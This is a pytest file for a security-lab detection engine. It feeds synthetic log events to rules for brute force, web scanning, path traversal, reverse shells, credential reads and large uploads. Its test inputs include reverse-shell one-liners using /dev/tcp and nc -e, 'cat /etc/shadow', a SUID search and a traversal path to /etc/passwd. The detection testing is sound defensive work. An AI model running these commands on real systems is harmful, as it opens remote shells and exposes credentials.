import json

import detect


def events(*items):
    return list(items)


def login(ts, success=False, source="10.0.0.5", user="admin"):
    return {"ts": ts, "event": "login_attempt", "source_ip": source, "user": user, "success": success}


def request(ts, path, source="10.0.0.5"):
    return {"ts": ts, "event": "http_request", "source_ip": source, "path": path}


def command(ts, text, source="10.0.0.5"):
    return {"ts": ts, "event": "shell_command", "source_ip": source, "command": text}


def upload(ts, size, source="10.0.0.5"):
    return {"ts": ts, "event": "upload", "source_ip": source, "bytes": size}


def rule_by_id(rules, rule_id):
    for rule in rules:
        if rule["id"] == rule_id:
            return rule
    raise AssertionError("rule {} missing".format(rule_id))


def test_brute_force_threshold_met(tmp_path):
    rules = detect.load_rules("detector/rules.json")
    items = [login("2026-12-30T10:00:0{}".format(i)) for i in range(5)]
    alerts = detect.run_detection(items, rules)
    assert any(alert["rule_id"] == "100100" for alert in alerts)


def test_brute_force_below_threshold(tmp_path):
    rules = detect.load_rules("detector/rules.json")
    items = [login("2026-12-30T10:00:0{}".format(i)) for i in range(4)]
    assert detect.run_detection(items, rules) == []


def test_window_excludes_old_attempts():
    rules = detect.load_rules("detector/rules.json")
    items = [login("2026-12-30T10:00:00"), login("2026-12-30T10:00:10"), login("2026-12-30T10:00:20")]
    items += [login("2026-12-30T12:00:00"), login("2026-12-30T12:00:05")]
    alerts = detect.run_detection(items, rules)
    assert not any(alert["rule_id"] == "100100" for alert in alerts)


def test_success_after_failures_requires_brute_force():
    rules = detect.load_rules("detector/rules.json")
    only_success = [login("2026-12-30T10:00:00", success=True)]
    assert not any(alert["rule_id"] == "100101" for alert in detect.run_detection(only_success, rules))
    burst = [login("2026-12-30T10:00:0{}".format(i)) for i in range(5)] + [login("2026-12-30T10:00:09", success=True)]
    assert any(alert["rule_id"] == "100101" for alert in detect.run_detection(burst, rules))


def test_web_scan_and_traversal():
    rules = detect.load_rules("detector/rules.json")
    paths = ["/admin", "/.env", "/wp-login.php", "/server-status", "/.git/config"]
    items = [request("2026-12-30T10:00:0{}".format(i), path) for i, path in enumerate(paths)]
    items.append(request("2026-12-30T10:00:09", "/static/../../etc/passwd"))
    alerts = detect.run_detection(items, rules)
    ids = {alert["rule_id"] for alert in alerts}
    assert "100102" in ids
    assert "100103" in ids


def test_reverse_shell_and_credential_rules():
    rules = detect.load_rules("detector/rules.json")
    items = [
        command("2026-12-30T10:00:00", "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"),
        command("2026-12-30T10:00:05", "cat /etc/shadow"),
        command("2026-12-30T10:00:10", "sudo -l"),
        command("2026-12-30T10:00:15", "find / -perm -4000 -type f"),
    ]
    ids = {alert["rule_id"] for alert in detect.run_detection(items, rules)}
    assert {"100104", "100105", "100106"} <= ids


def test_exfiltration_size_threshold():
    rules = detect.load_rules("detector/rules.json")
    small = [upload("2026-12-30T10:00:00", 1024)]
    large = [upload("2026-12-30T10:00:00", 4194304)]
    assert not detect.run_detection(small, rules)
    assert any(alert["rule_id"] == "100107" for alert in detect.run_detection(large, rules))


def test_severity_mapping_and_summary():
    rules = detect.load_rules("detector/rules.json")
    items = [login("2026-12-30T10:00:0{}".format(i)) for i in range(6)]
    items.append(command("2026-12-30T10:00:09", "nc -e /bin/sh 1.2.3.4 4444"))
    alerts = detect.run_detection(items, rules)
    summary = detect.summarize(alerts)
    assert summary["total"] == len(alerts)
    assert summary["by_severity"]["critical"] >= 1
    assert "T1059" in summary["by_mitre"]


def test_report_writers(tmp_path):
    rules = detect.load_rules("detector/rules.json")
    items = [login("2026-12-30T10:00:0{}".format(i)) for i in range(6)]
    alerts = detect.run_detection(items, rules)
    report = {"tool": "soc-lab-detector", "events_analyzed": len(items), "summary": detect.summarize(alerts), "alerts": alerts}
    json_path = tmp_path / "out" / "alerts.json"
    md_path = tmp_path / "alerts.md"
    detect.write_json(report, str(json_path))
    detect.write_markdown(report, str(md_path))
    loaded = json.loads(json_path.read_text(encoding="utf-8"))
    assert loaded["summary"]["total"] == len(alerts)
    text = md_path.read_text(encoding="utf-8")
    assert "# SOC lab detection report" in text
    assert "100100" in text
